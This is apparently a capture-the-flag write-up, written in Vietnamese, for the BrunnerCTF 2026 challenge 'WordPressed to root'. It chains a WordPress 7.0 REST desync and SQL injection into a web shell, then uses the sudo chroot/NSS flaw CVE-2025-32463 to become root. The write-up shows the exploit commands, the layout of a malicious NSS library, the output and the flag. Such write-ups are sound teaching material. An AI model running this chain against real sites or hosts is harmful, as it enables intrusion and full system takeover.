# WordPressed to root — BrunnerCTF 2026

## Tóm tắt

Bài này có hai lớp khai thác:

```text
WordPress 7.0
    │
    ├─ wp2shell
    │  CVE-2026-63030 + CVE-2026-60137
    │
    └─ command execution dưới www-data
           │
           └─ sudo 1.9.15p5
              CVE-2025-32463 (--chroot/NSS)
                    │
                    └─ root → /root/flag
```

Flag:

```text
brunner{tw0_cv3s_0n3_r00t}
```

## 1. Recon

Trang chủ để lộ WordPress `7.0` qua generator tag:

```html
<meta name="generator" content="WordPress 7.0" />
```

Bài viết `Documentation Platform Maintenance` nhắc đến Debian Trixie beta. Đây là hint cho bước local privilege escalation sau khi có web shell.

## 2. Initial access: wp2shell

WordPress `7.0.0` nằm trong nhóm bị ảnh hưởng bởi wp2shell:

- `CVE-2026-63030`: REST `/batch/v1` route-confusion/desync.
- `CVE-2026-60137`: SQL injection qua `WP_Query` parameter `author__not_in`.

Hai lỗi được chain thành in-band SQL read/write oracle, sau đó PoC tạo temporary administrator và web shell.

Kiểm tra:

```bash
python3 wp2shell.py https://TARGET --check
```

Kết quả mong đợi:

```text
[+] VULNERABLE: confusion desync + author__not_in SQLi confirmed via in-band UNION read
    RCE-capable (WordPress 6.9.0-7.0.1)
```

## 3. Local privilege escalation

Sau wp2shell, command chạy dưới user `www-data`. Dockerfile cài `sudo` từ Debian snapshot cũ. Kiểm tra được:

```text
Sudo version 1.9.15p5
```

`sudo` phiên bản này bị ảnh hưởng bởi `CVE-2025-32463`. Lỗi nằm ở việc `sudo -R/--chroot` xử lý NSS configuration bên trong chroot do attacker kiểm soát. Ta tạo:

```text
woot/etc/nsswitch.conf
libnss_/woot1337.so.2
```

Shared object có constructor chạy `setreuid(0,0)`, sau đó thực hiện lệnh dưới quyền root.

Chạy toàn bộ chain:

```bash
./exploit.sh https://wordpressed-to-root-10fcbb42669a73e7-global.challs.brunnerne.xyz
```

Kết quả xác nhận:

```text
uid=0(root) gid=0(root) groups=0(root),33(www-data)
brunner{tw0_cv3s_0n3_r00t}
root
```

PoC wp2shell tự xoá temporary WordPress admin, usermeta, oEmbed rows và web shell sau khi chạy command.

## Files

- `wp2shell.py`: PoC cho lớp WordPress.
- `exploit.sh`: wrapper chạy check, wp2shell RCE và sudo chroot LPE.

## References

- https://github.com/mcipekci/wp2shell
- https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/
- https://nvd.nist.gov/vuln/detail/CVE-2025-32463
